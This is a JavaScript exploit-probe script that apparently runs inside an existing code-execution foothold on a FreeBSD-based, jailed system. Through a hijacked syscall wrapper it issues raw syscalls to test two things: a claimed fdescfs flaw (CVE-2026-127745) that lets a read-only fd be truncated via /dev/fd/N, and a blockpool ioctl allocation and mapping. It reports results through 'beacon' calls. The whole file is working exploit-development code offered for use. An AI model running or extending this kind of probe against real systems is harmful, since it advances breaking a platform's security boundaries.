// probe221 — two safe leads in one boot.
//
// Part A (r0-r4): fdescfs (CVE-2026-127745). /dev/fd exists in the jail as a
//   directory.  fdescfs did not verify that the fd was open for writing before
//   fdesc_setattr() changed the size, so truncate("/dev/fd/N") works on a
//   read-only fd.  Tested on our own POSIX shm object: nothing system-owned is
//   touched.
//
// Part B (r5-r9): blockpool (653/654) with the correct ioctl struct.
//   The 0xc020a801 handler does:
//       size  = uap[0]                      (64K aligned, nonzero)
//       uap[3] & 0xffffff == 0              (uap[3]==0 -> ptype defaults 0x10)
//       start = max(uap[1], wrapper[0x38])  (0x4000000000 for container 0)
//       end   = min(uap[2], wrapper[0x40])  (0x4000000000 + pool_size)
//   probe217 passed end=0 -> min(0, pool_end)=0 -> hint>limit -> EINVAL, so the
//   allocator never ran.  Here end=~0 clamps to the pool end.
const p221_SYS_OPEN = 5;
const p221_SYS_WRITE = 4;
const p221_SYS_LSEEK = 478;
const p221_SYS_TRUNCATE = 479;
const p221_SYS_FTRUNCATE = 480;
const p221_SYS_SHM_OPEN = 482;
const p221_SYS_IOCTL = 54;
const p221_SYS_MMAP = 477;
const p221_SYS_BPOOL_OPEN = 653;
const p221_SYS_BPOOL_MAP = 654;

const p221_O_RDONLY = 0;
const p221_O_RDWR = 2;
const p221_O_CREAT = 0x200;

globalThis.POC_ROUNDS = 10;
globalThis.POC_QUIET = false;

let p221_fdpath = 0;
let p221_shm = 0;
let p221_data = 0;
let p221_trpath = 0;
let p221_stats = 0;
let p221_alloc = 0;

let p221_shm_fd = -1;
let p221_ro_fd = -1;
let p221_bpool_fd = -1;
let p221_bpool_va = -1;

function p221_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p221_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p221_hex(v) {
  if (v === null) return 'null';
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}

function p221_u64(addr) {
  const off = addr - native_context.stage.backing;
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return BigInt(lo) | (BigInt(hi) << 32n);
}

function p221_dump(addr, n) {
  try {
    return hex_bytes(read_memory(addr, n, 'P221_DUMP'));
  } catch (e) {
    return 'read=err';
  }
}

function poc_prepare() {
  p221_fdpath = p221_str('/dev/fd/0');
  p221_shm = p221_str('/glbrk221');
  p221_data = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(p221_data + i, 0x41 + (i & 0x1f));
  p221_stats = malloc(0x20);
  p221_alloc = malloc(0x20);
  for (let i = 0; i < 0x20; i++) {
    write8(p221_stats + i, 0);
    write8(p221_alloc + i, 0);
  }
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p221_SYS_OPEN, address: T.syscall_wrapper, args: [p221_fdpath, p221_O_RDONLY], tag: 'open_devfd0' },
      { rax: p221_SYS_SHM_OPEN, address: T.syscall_wrapper, args: [p221_shm, p221_O_CREAT | p221_O_RDWR, 0x180], tag: 'shm_rw' },
    ];
  }

  if (round === 1) {
    const fd = p221_prev(2);
    p221_shm_fd = fd === null ? -1 : fd;
    const f = fd === null || fd < 0 ? -1 : fd;
    return [
      { rax: p221_SYS_FTRUNCATE, address: T.syscall_wrapper, args: [f, 0x100], tag: 'ftruncate' },
      { rax: p221_SYS_WRITE, address: T.syscall_wrapper, args: [f, p221_data, 0x100], tag: 'write' },
      { rax: p221_SYS_SHM_OPEN, address: T.syscall_wrapper, args: [p221_shm, p221_O_RDONLY, 0], tag: 'shm_ro' },
    ];
  }

  if (round === 2) {
    const ro = p221_prev(3);
    p221_ro_fd = ro === null ? -1 : ro;
    const n = ro === null || ro < 0 ? 0 : ro;
    p221_trpath = p221_str('/dev/fd/' + String(n));
    return [
      { rax: p221_SYS_TRUNCATE, address: T.syscall_wrapper, args: [p221_trpath, 0x40], tag: 'trunc_devfd' },
    ];
  }

  if (round === 3) {
    const tr = p221_prev(1);
    beacon('P221_TRUNC', `shm_fd=${p221_shm_fd}|ro_fd=${p221_ro_fd}|trunc=${tr === null ? 'null' : tr}`);
    const n = p221_ro_fd < 0 ? 0 : p221_ro_fd;
    return [
      { rax: p221_SYS_LSEEK, address: T.syscall_wrapper, args: [n, 0, 2], tag: 'size' },
    ];
  }

  if (round === 4) {
    const size = p221_prev(1);
    beacon('P221_FDESC', `size=${size === null ? 'null' : size}|64=bypass,256=no_bypass`);
    return [];
  }

  if (round === 5) {
    return [
      { rax: p221_SYS_BPOOL_OPEN, address: T.syscall_wrapper, args: [0], tag: 'bpool_open' },
    ];
  }

  if (round === 6) {
    const fd = p221_prev(1);
    p221_bpool_fd = fd === null ? -1 : fd;
    const f = fd === null || fd < 0 ? -1 : fd;
    // {size=0x200000, start=0, end=~0, uap3=0}
    write32(p221_alloc + 0, 0x200000);
    write32(p221_alloc + 4, 0);
    write32(p221_alloc + 8, 0);
    write32(p221_alloc + 12, 0);
    write32(p221_alloc + 16, 0xffffffff);
    write32(p221_alloc + 20, 0xffffffff);
    write32(p221_alloc + 24, 0);
    write32(p221_alloc + 28, 0);
    beacon('P221_BPOOL_OPEN', `fd=${f}`);
    return [
      { rax: p221_SYS_IOCTL, address: T.syscall_wrapper, args: [f, 0x4010a802, p221_stats], tag: 'stats' },
      { rax: p221_SYS_IOCTL, address: T.syscall_wrapper, args: [f, 0xc020a801, p221_alloc], tag: 'alloc' },
      { rax: p221_SYS_MMAP, address: T.syscall_wrapper, args: [0, 0x200000, 0x33, 0x15000001, f, 0], tag: 'mmap' },
    ];
  }

  if (round === 7) {
    const stats = p221_prev(1);
    const alloc = p221_prev(2);
    const va = p221_prev(3);
    p221_bpool_va = va === null ? -1 : va;
    beacon(
      'P221_BPOOL_R1',
      `stats=${stats === null ? 'null' : stats}|alloc=${alloc === null ? 'null' : alloc}` +
        `|base=0x${p221_u64(p221_alloc).toString(16)}|st=${p221_dump(p221_stats, 0x20)}|va=${p221_hex(va)}`,
    );
    return [
      { rax: p221_SYS_BPOOL_MAP, address: T.syscall_wrapper, args: [p221_bpool_va < 0 ? 0 : p221_bpool_va, 0x200000, 3, 0, 0], tag: 'bpool_map' },
    ];
  }

  if (round === 8) {
    const map = p221_prev(1);
    let rd = 'n/a';
    if (p221_bpool_va > 0x1000) rd = p221_dump(p221_bpool_va, 0x20);
    beacon('P221_BPOOL_MAP', `map=${map === null ? 'null' : map}|va=${p221_hex(p221_bpool_va)}|data=${rd}`);
    return [];
  }

  beacon('P221_DONE', 'end');
  return [];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 10;
}

function poc_finish() {
  beacon('P221', 'end');
}
